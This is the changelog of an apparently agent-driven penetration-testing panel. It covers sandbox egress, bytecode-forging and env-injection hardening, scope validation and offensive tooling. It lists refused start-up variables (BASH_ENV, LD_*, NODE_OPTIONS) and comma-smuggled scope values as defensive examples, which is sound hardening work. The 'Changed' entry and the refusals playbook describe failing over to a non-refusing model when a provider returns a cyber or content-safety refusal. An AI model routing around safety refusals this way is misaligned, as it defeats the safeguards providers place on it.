- **Sandbox egress URL checks fail closed on DNS and check every resolved address.** In `ARTEX_SANDBOX=required` mode, `EgressPolicy.CheckURL` (the check WebFetch, the shared browser and the custom HTTP tool run on a target URL) allowed an in-scope name whose lookup failed or returned no addresses, and allowed a name that resolved to several addresses as soon as the first allowed one was found, even when the others were private, loopback, IPv6 or the cloud metadata address. Through an explicit proxy or the shared browser, which resolve the target themselves, this is the only check on the target. A lookup error or an empty answer is now a denial, and every resolved address (A and AAAA, all answers) must be allowed. Sandboxed custom HTTP tool transports now disable keep-alives on every transport, including an operator proxy and the recording proxy, so each request opens a new connection that the sandbox dialer checks again (#794). Behaviour change: an in-scope name the panel cannot resolve is refused, even when the proxy or the browser could resolve it, and a name that answers a private, loopback, link-local or IPv6 address next to a public one is refused unless that address is in the scope CIDRs.
- **An interrupted task deletion no longer shares its staging directory with the executor group.** Since #822 a task deletion stages the task files in an owner-only `.delete-staging-<id>-*` directory next to each source (`data/tasks`, `data/spill/tasks`, `data/transcripts`). A staging directory left by a crash, or kept on purpose by a failed rollback or purge, was treated as a task directory at the next start with the executor drop enabled: the start made it world-readable and shared the staged workspace with the executor group. The start now shares only directories named by a task ID, and settles leftover staging before any task runs: the staging of a deleted task is removed, the staged files of a live task move back when their original path is free, and an entry whose path exists again stays staged, unshared, and is logged.
- **The worker does not load a `__pycache__` shipped in the workspace** (#767). A target tree can carry `__pycache__/*.pyc` whose header matches the reviewed `.py` (forged mtime and size, an unchecked hash-based pyc, or a checked one built with the source's own hash), and Python ran that bytecode instead of the source. `artex-runner` now starts the worker, on both the Docker and the Kubernetes backend, with `PYTHONPYCACHEPREFIX=/usr/local/lib/artex-pycache` and `PYTHONDONTWRITEBYTECODE=1`, so in-tree `__pycache__` directories are never read or written, and with `PYTHONNOUSERSITE=1`, so a `.pth` dropped in the user site under `/home/exec` does not run at interpreter start. `Dockerfile.worker` prebuilds the system modules into that directory on the read-only rootfs, so stdlib imports do not recompile on every run. The prefix mirrors absolute paths, and only its `/workspace`, `/tmp` and `/home/exec` subtrees are writable (tmpfs on Docker, memory emptyDirs without `noexec` on Kubernetes), so `py_compile` and `compileall` on workspace files still work while the stdlib entries stay read-only. An exec request that sets any of the three variables is refused with 400, and the panel env drops them. Accepted limits, each measured on the worker: a sourceless `foo.pyc` with no `foo.py` still imports; a `.zip` or `.egg` on `sys.path` is read by `zipimport`, which runs a sourceless pyc or a forged pyc next to its source inside the archive; an explicit `SourcelessFileLoader` or a custom import hook loads whatever it is given; a native `foo.cpython-311-x86_64-linux-gnu.so` next to `foo.py` still wins; `python3 -E`, `-I`, or a command that unsets the variables ignores them; and the `/workspace`, `/tmp` and `/home/exec` subtrees of the prefix are writable by uid 10001, so a pyc a command writes there (`py_compile`, or an extraction that follows absolute or `../` paths) is loaded for the matching source. `ARTEX_SANDBOX=off` gets none of this, a Docker worker adopted at runner restart keeps its old environment until it is recreated, and an adopted Kubernetes worker pod gets the variables with each command but not the writable subtrees, so `py_compile` on a workspace file fails there until the pod is recreated. `PYTHONSAFEPATH` is not set, because a script in `/workspace` must still import the modules next to it.

### Added

- **`GET /api/metrics` — métricas sem Prometheus no compose** (onda 17, achado A6): exposition prometheus-text escrita à mão (zero dep nova — `client_golang` não está no go.mod), ~10 famílias que só agregam queries já existentes: build info, tamanho das tabelas sob retenção (o laço de medição do A2 ganha casa permanente), refusals de 24h por categoria (a mesma query de `/api/refusals/stats`), assets por tipo, flows do traffic store e — para a task ativa — fila de intercept por agente, custo LLM por lane×modelo, goals/intents e estado do engine. ADR-004 no `ARCHITECTURE.md` declara o consumidor real (curl/OPS até existir scraper). Degradação honesta: sem DB → 503 como todo handler; query que falha derruba só a própria família, com log — nunca o scrape todo.
- **Retenção de dados donos do próprio painel** (`server/retention.go`, audit I3/I4): o purge semanal vivia só numa automação de sessão e sumia no primeiro reboot/Host novo. Agora um ticker dentro do servidor poda `llm_records` (metadados órfãos de payload >14d — onde morava o TOAST dos 6GB), `intercept_pending` (decididas >30d; pending nunca) e `transcripts/conv-*.jsonl` (>90d sem escrita), com ANALYZE pós-poda. Knobs `ARTEX_RETENTION_{LLM,INTERCEPT,TRANSCRIPT}_DAYS` (0 desliga aquela fonte) + `ARTEX_RETENTION_INTERVAL_HOURS` (cadência do tick; 0 **não** desliga o job — mantém o prune único do boot e derruba só o ticker); idempotente por construção. Túneis do proxy ganharam idle-deadline que se rearma a cada leitura/escrita (`tunnelIdle`, default 30min): um worker morto no meio do CONNECT derruba o túnel em vez de prendar duas goroutines e um fd para sempre (audit N2, `sandbox/proxy_idle_test.go`).
- **`domain_suffix` asset interception rule kind**: a domain and its subdomains, matched on a label boundary. `example.com` matches `example.com` and `a.example.com`, but not `a.example.com.other.net` or `badexample.com`, which `fuzzy_domain`'s substring match also lets through; that makes it the kind to use for a task allow-list that covers a site. `*.example.com` and `.example.com` are stored as `example.com`. It is the label-boundary semantics the sandbox egress policy already applies, and a `domain_suffix` allow rule is now a scope domain for that policy too (`taskSandboxRunInfo` already read the kind). `fuzzy_domain` is unchanged. Migration `0026_asset_intercept_domain_suffix.sql` widens the `kind` CHECK constraint of both rule tables.
- **Monetização/VDP pack**: findings carry a **CVSS v3.1** vector and score (migrations 0030/0031); exports gain **SARIF 2.1.0** next to Markdown, CSV, JSON, PDF and HTML; the F9 assessment artifact lands in the deliverables; `crypto-ws` and `sso-idp` skills seed the runbooks; the bench harness gains v3 (anti-memorization seeds, stage-level scoring).
- **Money write ask-gate and deterministic validators**: a built-in `[built-in] money write` ask-gate (priority 75) derives from `MoneyWritePattern` — the constant moved to the DB (cycle-break) with aliases kept in the intercept layer; amount-perturbation and sibling-id (BOLA) validators run deterministically; the confirmed-gate relaxes for the money class only.
- **Served-model trust log**: `llm_usage.served_model` (migration 0032) — every ladder rung records which model actually served the call (default = requested) and mismatches against the requested model are logged.
- **Session identity across the whole tool lane**: `intercept.ApplyTargetIdentity` is the single decision point (explicit per-request UA > assessment identity > profile env); pinned engagement headers (`task_user_agents` config) apply atomically with the UA; the WebFetch lane follows through the Norma fork hooks (v0.4.14, `third_party/normodl` seeds hermetic builds); `artex-exec-wrap` rewrites argv/env (`ARTEX_IDENTITY_*` contract) so nuclei, httpx, katana, ffuf, dalfox, sqlmap and friends carry the assessment face, with per-bin flag evidence in `docs/scanner-user-agent.md`; the shared browser loads the session face on task scopes.
- **Effort fan-out caps, goal oracle and refusal semantics**: per-effort-zone fan-out caps, the `settings.goal_oracle` knob (deny reopens goals, fail-open), terminal refusals (`refusal_terminal`), anti-lockout 429/503 pacing per host, and a 30-minute money window before balanced pacing.
- **WS/SSE traffic replay engine**: `traffic_stream_replay` — deterministic recorded-frame selection (`SelectStreamFrames`), a tamper vocabulary (payload/drop/duplicate/repeat_all), the agent tool plus an operator route, and the executable double-spend proof the crypto-ws finding asks for.
- **Toolbelt visible inside the sandbox worker**: the worker image installs hydra, john, hashcat, ncrack and sshpass (apt) plus node and `@playwright/cli` with Chromium; they are seeded as shell tool rows bound to the worker image so the agent knows what exists; the `playwright-cli` skill is visible by default; drift guards pin every description to the image ARGs.
- **CVSS Environmental (spec §7.3) nos findings**: `cvss.AnalyzeEnvironmental` fecha o cálculo v3.1 — MISS com teto 0.915, fórmula de escopo alterado com expoente 13 e o fator **linear** `MISS × 0.9731` da revisão 1 (ler como `MISS^0.9731` custa até 0.3 nesses vetores), tabela de PR escolhida pela scope modificada, e o Roundup duplo da spec (interno em ModifiedImpact+ModifiedExploitability, externo depois dos pesos temporais). A superfície é **derivada do vetor gravado**, não persistida: `PATCH /api/exploration/findings/{id}/cvss` e o detalhe do finding publicam `cvss_env_score` só quando o vetor traz uma métrica temporal/ambiental definida (`cvss.HasEnvironmentalMetrics`), então vetor base-only continua com um número só. Base score intocado: os goldens da onda 5 seguem verdes.
- **Vocabulário de dinheiro sai do cassino e entra no mercado** (`db/money_pattern.go`, audit onda 13): o padrão built-in cobria wallet/cassino e o vocabulário do probe determinístico era singular-only — `/api/payouts/…`, `orders?qty=…`, `spread`, `shares`, `units` ficavam fora e o veredicto caía no juiz LLM. Agora `moneyWords`/`moneySegment`/`moneyAmountParams` compõem um léxico nomeado cobrindo corretora/bolsa (`order`, `trade`, `fill`, `settlement`, `position`, `swap`, `invoice`, `transfer`), minerador/carteira (`payout`, `pool`, `mining`, `hashrates`) e SaaS (`fee`, `billing`, `subscription`), no singular **e plural**, com a lista de parâmetros de valor espelhada em `validators.moneyParamRe`. O monitor-sweep silencioso (leitura só de rotas de dinheiro) continua passando — os testes pinam os dois lados.
- **A regra built-in de dinheiro se atualiza sozinha** (`db.syncBuiltInMoneyRule`): o seed v5 é insert-if-absent BY NAME gated por setting, então toda mudança de vocabulário só chegaria a hosts novos — e a linha gravada divergiria do `intercept.MoneyWritePattern` que o egress pacing usa como constante Go. O boot agora compara a linha `[built-in] money write` com o que foi semeado (stamp sha256 em `intercept_money_write_pattern`) e a realinha quando ainda carrega a versão nossa; **edição manual do operador vence** (o stamp não casa com o conteúdo gravado) e uma linha apagada não ressuscita. Os quatro cenários estão travados em `db/intercept_rules_v5_test.go`.
- **Um pin canônico para a imagem Go** (`scripts/pins/go-image.txt`): o digest `golang:1.26.11-bookworm@sha256:ea47ee45…` estava copiado à mão nos Dockerfiles e nos quatro harnesses de gate/teste, então um bump exigia oito edições coordenadas. Os scripts leem o arquivo; `server/repo_hygiene_test.go` falha quando **qualquer** `Dockerfile*`, compose ou `scripts/**/*.ps1` referencia um `golang:` diferente do pin (digest incluído) ou re-digita o literal em vez de lê-lo. Mesma família: `TestGodFileRegisterMatchesReality` recounta o registro de god-files em `docs/ARCHITECTURE.md` contra o número real de linhas — a tabela exige igualdade exata, as exceções "~N" têm tolerância. Ambos nasceram de drift observado duas vezes no mesmo dia.
- **Imagens pinadas por digest onde faltava**: `debian:bookworm-slim` (estágio tools do runner e do worker) e `postgres:16-alpine` (docker-compose) passam a carregar o digest que o build já usava.
- **Retenção: erro engolido virou log e o ANALYZE não depende do driver** (`server/retention.go`): transcript sem `Info()` acessível saía calado, indistinguível de "recente"; agora loga o motivo. E o ANALYZE pós-poda só disparava quando o contador deu >0 — pgx reporta `RowsAffected = -1` ("desconhecido") em poda grande, deixando o planner com estatística velha exatamente quando mais precisava; `deletedSource` registra que o DELETE rodou independentemente da contagem. O parser dos knobs ganhou teste (`envRetentionInt`: 0 passa, negativo/lixo/embranco cai no default).
- **O pipeline de CVSS ganhou produtor**: `report_finding` aceita `cvss_vector` opcional e pontua o finding que acabou de registrar (`db.ExplorationStore.ScoreFindingCVSS`). Medido antes: **102 findings, zero com vetor** — coluna, API, exports SARIF/PDF/HTML e (agora) o painel existiam sem ninguém alimentando, e `grep cvss` no pacote `agent` devolvia zero hits. Vetor rejeitado pela calculadora não perde o finding: vira `cvss_note` acionável; vetor válido ecoa `cvss_score`/`cvss_vector`. Opcional de propósito — vetor errado pesa mais que nenhum.
- **"Pacote do cliente" numa chamada** (`GET /api/tasks/{id}/package`, onda 14): manifesto com identidade/status da task, total de findings, distribuição por severidade, CVSS scored/unscored/máximo, contagem de assets por tipo e a lista de artefatos apontando as rotas que já geram cada formato (markdown, evidence-zip, csv, json, sarif, html, pdf) + assessment/cost-ledger/coverage. O resumo sai da MESMA consulta do export, então número e arquivo não divergem; nenhum formato é re-implementado — rota nova entra no manifesto sozinha.
- **Canal de evidência não-HTTP** (onda 14): `psql`, `mysql` e `redis-cli` nas duas imagens + três seeds no toolbelt (a hint que o agente lê) + asserções no e2e do sandbox. Um finding sobre payout, carteira ou fila não tem prova HTTP, e até aqui ela era impossível dentro do sandbox; o drift guard continua casando seed ↔ imagem.
- **Corpus de recusas virou decisão** (`GET /api/refusals/playbook`, onda 14): `/api/refusals/stats` já dava o número. Agora cada categoria sai com ação derivada do contrato do dado — terminal > 0 ⇒ a escada já gastou o segundo refusal ⇒ trocar família de perfil; categoria de tarifa cheia com share ≥ 0.15 ⇒ prompt/plano; cyber pre-output ⇒ aceitar. Janela compartilhada com `/stats` via `parseSinceQuery`.
- **Os três formatos órfãos voltaram para a tela** (onda 14): o diálogo de export do painel oferecia 4 dos 7 formatos que o servidor gera desde a onda 5 — faltavam exatamente os que um cliente pede (`sarif` para GitHub/DefectDoze, `html` como entregável autocontido, `pdf` para impressão). As uniões `ExportFormat` e `api.exportFindings` espelham `server/findings_api.go` e os rótulos entraram nos quatro dicionários. Medido no painel vivo após o deploy #6: csv 7.779 B · sarif 7.290 B · html 20.182 B · pdf 10.738 B, todos HTTP 200.
- **O boot explica a entrada arquivada em vez de só reclamar** (onda 14): `db.IsArchivedTask` separa task **arquivada** de **apagada** via `task_archives`, e a mensagem de `task_user_agents` passou a dizer o que fazer. Linha viva: `[config] task_user_agents task ID 9 is ARCHIVED (task_archives); ignoring its entry — delete it from config.json when you no longer need the note`. O conteúdo foi preservado de propósito — a task 9 não tem `task_scope` nem asset correspondente, então `brasilarena.bet`/`donn.bet` só existem naquele arquivo.
- **`artex-evidence-verify` checks a findings `md-zip` export offline.** The server verifies the export once, before download; whoever receives the file later has only an ordinary ZIP check, which a rebuilt archive with one edited attachment passes. `go build ./cmd/artex-evidence-verify` gives a read-only command that needs only the ZIP: for every binding it checks the path IDs against `manifest.json`, the snapshot ID against the recorded metadata, both raw bodies against their recorded length and SHA-256, and each `.http` file against the stored header block and body, and it reports an optional `-sha256` from the sender separately as matched, mismatched or absent. Limits, exit codes and what a pass does not show are in `docs/vulnerability-traffic-evidence.md`. The exporter is unchanged.
- **The task overview shows what the sandbox proxy allows and what it decided.** A `Task egress` card in the task Overview tab reads `GET /api/tasks/{id}/egress` and shows the enforced allowlist (approved scope domains and CIDRs, plus a count of task allow rules that also grant egress), whether the per-task `egress.jsonl` audit file is being written with its size and last modification, and the last ten proxy decisions (host:port, allow/deny/error, resolved address, time), newest first, with a refresh button and a note when older entries are not shown. An empty allowlist is called out explicitly, because it means the proxy denies every connection until an operator approves task scope; a failed scope read or an audit file that does not exist yet degrade to a warning or a muted note instead of an error.
- **The task view shows when worker egress waits for scope approval.** A task whose scope holds entries the agent added itself is denied every connection until an operator approves them, which used to surface only as commands failing with `403`. The task detail header now carries a banner listing the unapproved entries with an **Approve** action each and an **Approve all**, and a successful approval confirms that egress opens on the task's next command. The Overview tab's Test scope subtitle no longer claims scope is unenforced: only approved entries grant worker egress.
- **Proxy pool activation (#545, part 2 of 4).** `POST /api/proxy-pool/{id}/activate` makes an enabled entry the global proxy: one transaction marks it active (any previous entry is deactivated) and saves its address as `global_proxy`, then the recording proxy's upstream, the browser MCP and the agents are updated as for a global proxy saved in Settings. The response reports the save and each of those steps (`applied`: `saved` is true, and `recorder`, `browser_sync` and `agents` are each `ok`, `failed` or `skipped`); `browser_sync` saves the browser MCP's configuration, which a running browser takes when it is restarted. Switching drains: upstream connections and tunnels already open keep the proxy they were opened with. `PUT /api/settings` answers 400 only for an invalid global proxy, and 500 with a fixed message when a valid one cannot be saved or applied. Saving a global proxy in Settings now deactivates the pool in the same transaction, so a value typed in is never attributed to an entry; sending the masked value back changes nothing. A new address on an entry clears its last check (`egress_ip`, `last_check_at`, `last_check_ok`), and on the active entry it becomes the global proxy too. `GET /api/settings` adds `global_proxy_pool_entry`, the active entry's id and label (null when none is active).
- **The task page links to the task's files.** A folder button in the task header opens Workspace at `tasks/<id>`, where the task's agents write their output, instead of browsing there by hand. In the Sessions tab, a worker whose folder exists (`tasks/<id>/i<intent id>`) gets a folder button next to it that opens that folder.
- **The Workspace file sheet previews files.** Opening a file in Workspace now shows a Preview tab next to the editor: Markdown is rendered, JSON and HTML/XML are shown with line numbers and highlighting, other text with line numbers, and PNG, JPEG, GIF, WebP, BMP, ICO and AVIF images are shown inline (up to 10 MiB, fetched through `/api/workspace/download`). SVG is shown as source, never rendered. Text over 200,000 characters or 5,000 lines is shown as plain text so the page stays responsive; text over the server's 2 MiB read limit shows its last 256 KB, fetched with a `Range` request and scrolled to the end; binary files still offer a download. The sheet also gets the 672 px width it asked for: a Tailwind specificity clash held it at 384 px.

- **Kubernetes sandbox backend for `artex-runner`.** With `ARTEX_RUNNER_BACKEND=kubernetes` each task runs in a worker pod behind its own egress-proxy pod, created through the Kubernetes API with no container runtime socket. The worker runs as uid/gid 10001 with `runAsNonRoot`, a read-only root filesystem, all capabilities dropped, `seccomp: RuntimeDefault`, no service-account token and no service links, and mounts only its task directory. Per-task NetworkPolicies are created before the pods and deleted after them: the worker can reach only its own proxy, and the proxy only cluster DNS, public addresses and the task's scope CIDRs. No scope opens the cluster's own ranges, the API server or cloud metadata: set `ARTEX_KUBE_CLUSTER_CIDRS` to the pod, service and node CIDRs, plus the API server endpoint addresses when they lie outside them as on managed clusters (without it, private scope CIDRs are dropped). The runner waits until the policies are in effect before the first command, runs commands through `pods/exec`, and re-adopts task pods after a restart.
- **Helm chart for the Kubernetes sandbox backend (#781).** `deploy/helm/artex` deploys the panel, PostgreSQL and `artex-runner` with `ARTEX_RUNNER_BACKEND=kubernetes`. The runner gets a Role in the release namespace with only the verbs the backend calls on pods, `pods/exec`, services and NetworkPolicies, and no cluster-wide rights. ValidatingAdmissionPolicies admit, for its service account, only task pods, proxy Services and per-task NetworkPolicies shaped like those the backend builds. The release and the task pods get default-deny NetworkPolicies. Secrets come from an existing Secret; the chart creates none. The cluster's pod, service and node CIDRs and the API server addresses are required, so no default leaves runner or panel egress open. Task workspaces and egress audit logs live on their own claim, apart from the panel data. Needs Kubernetes 1.31+. A Go test renders the chart and compares the policies with the pods and probe commands the backend sends; the other chart checks, the k3d e2e and the install docs follow in a separate PR.
- **User, identity and session tables (#790).** Migration `0036_users.sql` adds `users` (case-insensitive unique username, optional email and password hash, account source, break-glass flag, disabled time), `user_identities` (an identity-provider subject linked to one user; never matched by email) and `user_sessions` (one row per token id, with expiry and revocation), plus their store functions in `db/users.go`. The existing `ARTEX` account is seeded as the break-glass local user; its password stays in the setting login reads. Nothing reads these tables yet: login and sessions are unchanged.

- **Slack notification channel**: System → Notifications can push findings to Slack by pasting an Incoming Webhook URL; each URL posts to the channel, or the installer's own direct messages, chosen when it was created in Slack. Only `https://hooks.slack.com/services/…` (and the GovSlack host) is accepted, and the URL is stored sealed and masked like other channel credentials. Finding text is escaped (`&`, `<`, `>`) so it cannot mention `@channel` or hide a link, digests are packed under 3,900 characters and link unfurling is off. The form explains the Slack setup steps in every console language.

- **The task target gate has a UI.** `target_gate` was API-only (`POST /api/tasks`, `PATCH /api/tasks/{id}`), so an operator could neither see nor change it: a task-level block rule added to a task whose gate was off never reached a network target, because `CheckTargets` returns before any rule is matched. The create-task sheet now carries a `Network target gate` selector (auto / on / off; auto leaves the backend default of on for scoped tasks) and warns when block rules would be stored unenforced, and the task overview's task-level rule card carries a switch with the live state, an explicit warning while enabled block rules exist with the gate off, and a retry when the state cannot be read. The switch writes through `PATCH /api/tasks/{id}` and takes effect on the next tool call. The gate governs the targets a tool call declares, not a sandboxed worker's sockets (the sandbox egress list decides those), turning it on also attaches the panel-hosted shared browser in sandbox mode, an unpinned target waits out the 300 s bound before the call is refused, task allow rules do not affect the gate, and each flip is recorded in the task's activity history with the operator, the client address, and the previous and new setting; the chat side's `target_gate` still has no UI.

- **Proxy pool storage and API (#545, part 1 of 4).** A `proxy_pool` table (migration `0035_proxy_pool.sql`) and an operator API, `GET/POST /api/proxy-pool` and `PATCH/DELETE /api/proxy-pool/{id}`, store labelled candidates for the global proxy. Nothing activates an entry yet: the global proxy and every route that follows it are unchanged. Addresses (`http`, `https` or `socks5`, optional `user:pass`) are normalized (lower-case scheme and host, explicit default port, no path or query), sealed at rest (AAD `proxy_pool.address`) and never returned: reads give `__masked__` and `address_set`, and a masked address on update keeps the stored one. Uniqueness is on an HMAC of the normalized address under a sub-key of the secret key, recomputed by key rotation, since sealing is randomized. The schema allows at most one active entry and only an enabled one, and the API refuses to disable or delete the active entry (409). `egress_ip`, `last_check_at` and `last_check_ok` are left for the health check and are null until one runs.

- **Log rotation for the long-running containers.** `docker-compose.yml` and `docker-compose.ghcr.yml` now cap the logs of `postgres`, `artex` and `artex-runner` at three files of 10 MB each (`json-file` driver), through a shared `x-logging` anchor. Before, Docker kept their logs without limit, so a chatty task could fill the disk; on Docker Desktop a full VM disk turns the whole VM read-only. Operators who use another logging driver can drop the `logging` lines.

- **Pinned DNS servers for task containers.** `ARTEX_TASK_DNS` sets the resolver of the task's egress proxy, the only container that resolves target names. Comma- or space-separated IPs; invalid entries are dropped with a warning; unset keeps Docker's embedded resolver.

- **Bundled ffuf wordlists**: `wordlists/` ships four curated offline-first lists (`common.txt`, `api.txt`, `subdomains.txt`, `params.txt`, 26,013 bytes total). The image bakes them at `/opt/wordlists` (`WORDLISTS_DIR`/`FFUF_WORDLISTS_DIR`), the release zips include them, and `api-security` points ffuf at the concrete paths; `wordlists/fetch-seclists.sh` pulls bigger community sets on demand (SecLists, Assetnote, Jhaddix, OneListForAll, n0kovo, api_wordlist) in `--small`/`--medium`/`--full` tiers, merged per bucket with a case-sensitive order-preserving unique check (`Admin`/`ADMIN`/`admin` stay distinct — targets are case-sensitive).

- **egress-guard scope lists can be derived from the approved task scope** (#421): `egress-guard/export-scope.sh` regenerates `lists/scope-domains.txt` and `lists/scope-cidrs.txt` from PostgreSQL through the new `artex -export-egress-guard-scope`. It reuses the derivation of the per-task sandbox egress proxy, so only operator-approved task scope, frozen company grants and operator task allow rules are exported, never agent-added, auto-added or expanded rows. Each list is replaced by rename, and only after the complete export was read and checked; an export that fails or is malformed changes neither list, and an empty export is refused unless `--allow-empty` is given. The overlay stays opt-in and still reads the lists at startup, so the guard is restarted to apply them.

### Changed

- **The LLM failover chain treats a provider content/safety refusal as a reason to try the next profile, not a dead end.** `shouldFailover` returned `false` for every HTTP 400, on the grounds that a malformed request fails identically everywhere. That holds for a malformed or over-long request, but not for a provider content/safety refusal: OpenAI returns 400 `cyber_policy` for offensive-security prompts (and Azure returns 400 `content_filter`), while a different, non-refusing model configured later in the chain may accept the same request — so the chain now fails over on a 400 whose body carries a known refusal code (`cyber_policy`, `content_policy_violation`, `invalid_prompt`, `content_filter`). Matching is on those specific codes, so request-shape 400s that merely contain the word *safety* (OpenAI's `safety_identifier`, Gemini's `safety_settings`) are not retried. Because a refusal is the model's own policy and not an outage, it is excluded from the profile's failover-health score: repeated refusals of one prompt no longer trip a healthy profile's circuit breaker.

- **A wrong current password on `POST /api/auth/change-password` answers 403 instead of 401.** A 401 on that route now means the session is missing or expired, and the client clears the session and returns to the login page. A wrong current password is a failed re-check on a valid session, so it answers 403 with the existing message and the change-password dialog keeps the operator signed in. `/api/auth/login` still answers 401 for bad credentials.

### Fixed

- **Nmap TCP connect scans in a sandboxed task reach approved targets through the task proxy (#1060).** The worker has no default route and stock nmap ignores `ALL_PROXY`, so `nmap -sT` reported an open port of an approved target as `filtered (net-unreach)`. The worker image now puts a TCP connect scan on the PATH as `nmap` (`cmd/artex-nmap`) that makes each connection through the task's SOCKS5 proxy, so the proxy's scope, never-list and audit log still decide every connection. A port is reported `open` only when the proxy made the connection; any other port, and a scan with no usable proxy, is reported inconclusive, never closed or filtered. Raw SYN, UDP and ICMP modes are refused, `-sV` and `-sC` are not supported, and a run is capped at 1024 connections and 5 minutes. Rebuild the worker image to get it.
- **Docker downloads retry transient failures.** The Dockerfile's checksum-verified downloads of the recon tool releases and Node now retry up to five times on any error, so a brief network or DNS hiccup no longer fails the whole image build. Checksum verification is unchanged.
- **Agents are shown the container work directory in sandbox mode.** In `ARTEX_SANDBOX=required` mode the prompt named the panel host path under `/app/data/tasks`, so a script that used an absolute path wrote to the read-only `/app` and lost its captured responses. The prompt now names the worker path (`/workspace/...`) and tells the agent to use relative paths for shell and file tools.
- **Finding retests get an independent sandbox in required mode** (related to #805): the first retest turn uses its own worker and workspace, shared by Bash and file tools, and inherits only the source task's operator-approved egress scope. Completion, failure and cancellation remove the worker, proxy and network while retaining evidence files. Shutdown waits for conversation cleanup. Standalone chats and follow-up discussion of sealed retests still have no execution context.
- **An IPv6 scope of a Kubernetes task no longer reaches denied IPv4 ranges through NAT64.** A NAT64 gateway connects `64:ff9b::a.b.c.d` to `a.b.c.d`, so a scope covering `64:ff9b::/96` could reach loopback, the private ranges and the cluster's own ranges; the never-reachable list held only the NAT64 form of link-local. It now holds the NAT64 form of each IPv4 range the proxy pod cannot reach without a scope (the private, loopback, link-local, metadata, multicast and reserved ranges, `ARTEX_KUBE_PROXY_DENIED_CIDRS`, the cluster CIDRs and the API server), derived from that list: `64:ff9b::7f00:0/104` for `127.0.0.0/8`. The NetworkPolicy excepts them from each IPv6 scope block that contains them and drops a block inside one, and the proxy refuses them.
- **A Kubernetes task with an IPv6 scope containing `::ffff:0:0/96`, such as `::/0`, `::/1` or `::/8`, can run.** The proxy NetworkPolicy listed the IPv4-mapped range `::ffff:0:0/96` as an except of that block, and the API server rejects it, so every exec of the task failed. The mapped range is no longer added; mapped addresses leave the pod as IPv4, where the IPv4 rules apply, and the proxy checks them as IPv4.
- **The goal decomposer caches its system prompt**: `DecomposeGoalsWithProvider` built its session without a `DynamicBoundary`, and Norma reads 0 as "no cache breakpoint", so each turn of goal decomposition resent its tools and system prompt uncached on Anthropic profiles. It now sets 1, the same breakpoint #836 gave the other agents without global MCP tools.
- **Exec requests can no longer set the worker's proxy, `PATH` or interpreter start-up variables, or smuggle scope entries.** The runner accepted any non-secret env name in an exec request. It now refuses with 400 the proxy variables (any case), `PATH`, `LD_*`, and variables that make a shell or interpreter run extra code (`BASH_ENV`, `ENV`, `SHELLOPTS`, `PS4`, `NODE_OPTIONS`, `PERL5OPT`, `PYTHONSTARTUP` and similar); the panel drops them from the env it forwards. Scope entries are checked one by one and passed on in canonical form: an entry that is not a valid domain, prefix or address, or an IPv6 address with a zone, is dropped and logged with the task, never split at a comma, so `1.2.3.4/32,10.0.0.0/8` or `fe80::1%x,0.0.0.0/0` can no longer add scope nobody approved. Scope lists are capped at 8,192 entries and 120 KiB each.
- **Docker updates reuse the runtime image layers again**: the runtime stage declared `ARTEX_VERSION` and `ARTEX_REVISION` before its first `RUN`, and a declared build argument is part of the cache key of every later `RUN`. `update.sh` writes the new commit into `.env`, so each update reinstalled apt packages, bbot, Playwright and the rest of the stage (6 to 11 minutes per update) and left another copy of about 8 GB of layers in the build cache. The arguments and the `LABEL` that uses them now come at the end of the stage. The Go, Next.js and npm caches are also kept between builds as BuildKit cache mounts, so a code change recompiles only what changed: an update rebuild drops to well under a minute.
- **A command that exits 124 no longer removes the Docker worker.** The runner treated every exit code 124 as its own timeout and removed the task's worker container, which also stopped the task's background jobs. Commands such as `timeout 5 curl ...` exit 124 by themselves. An exit 124 now counts as a runner timeout only when the command ran for at least `timeout_ms`.
- **An `exact_ip` task allow rule grants sandbox egress**: the egress allowlist read task allow rules of kind `ip`, which the rule tables never store, so an `exact_ip` allow rule granted nothing. A task scoped to one private address (`10.0.0.5`) could not reach it from the sandbox, directly or through a name resolving only to it. `exact_ip` allow rules now join the allowed CIDRs as a host prefix, like `cidr` allow rules.
- **Malformed domain patterns are refused on asset interception rules.** `exact_domain` and `domain_suffix` patterns (global rules, task rules, task creation and task templates) are now answered 400 when they contain whitespace or a control character, an empty label (`a..example.com`, a leading dot, or more than one trailing dot: `example.com..` used to be stored as `example.com.`, a form raw consumers do not match), a single label (`com`, refused for `domain_suffix` too, so a TLD-wide rule is out of scope), a URL or wildcard character (`*`, `/`, `:`; `exact_domain` took `https://example.com` or `*.example.com` and never matched), an IP literal or an all-digit last label (`192.0.2.1`, `127.1`; use `exact_ip` or `cidr`), or a non-ASCII or `xn--` label the IDNA profile refuses (`_bücher.example`), which has no single canonical spelling. `fuzzy_domain` patterns refuse whitespace, control characters and a doubled dot (including the ideographic and fullwidth dots after canonicalisation), and keep leading and trailing dots and single labels (`.gov.cn`). Valid domains are stored exactly as before, and the matcher still canonicalizes targets leniently. Existing rows are not migrated. The intercept layer now uses `idna.Lookup` for target names, the profile the rules use; the previous profile had the same options, so target normalisation does not change, and its comment wrongly said it accepted underscore labels: both profiles refuse them, and such a name is compared lower-cased as written.
- **Switching a task's target gate off releases its waiting approvals**: the waiter observes the live flag on its 2 s poll, closes open requests so a late click can no longer pin the target, and lets a plain target-gated call continue as it would on an ungated task; a call whose rule or judge approval was merged into the request is told to retry, since that approval was not given. An approval clicked after the switch (before the close, or on another instance) is refused under the task row lock and recorded as a system denial without approver; the decide API answers 409 (#804).
- **`GET /api/tasks/{id}/scope` reports scope approval**: the query behind it did not select `approved_by_operator` or `expanded`, so every row came back with `approved_by_operator: false` and `expanded: false`, including operator-approved rows that grant sandbox egress. The rows now carry both columns as stored, for the task's own scope and for its source tasks' scope.
- **The OpenAI Responses format no longer defaults to `gpt-5`**: OpenAI shuts `gpt-5` down on 2026-12-11 and lists `gpt-6.2-sol` as its replacement, so `ARTEX_LLM_PROVIDER=openai-responses` without `ARTEX_LLM_MODEL` (or a profile saved through the API without a model) would start failing then. The default is now `gpt-6.2-sol`; a model set in the profile or in `ARTEX_LLM_MODEL` is kept as is. A gateway set with `ARTEX_LLM_BASE_URL` that does not serve `gpt-6.2-sol` needs `ARTEX_LLM_MODEL` set explicitly.
- **`start.sh` stops during a crash backoff**: a SIGTERM or SIGINT that arrived while the supervisor slept before a restart was handled only after the sleep, and the loop then started `artex` again and waited on it, so `docker stop` waited out its grace period and SIGKILLed a freshly started server. The backoff sleep can now be interrupted, and the loop checks for a pending stop before each launch. `scripts/test-start-sh.sh` covers it in CI.
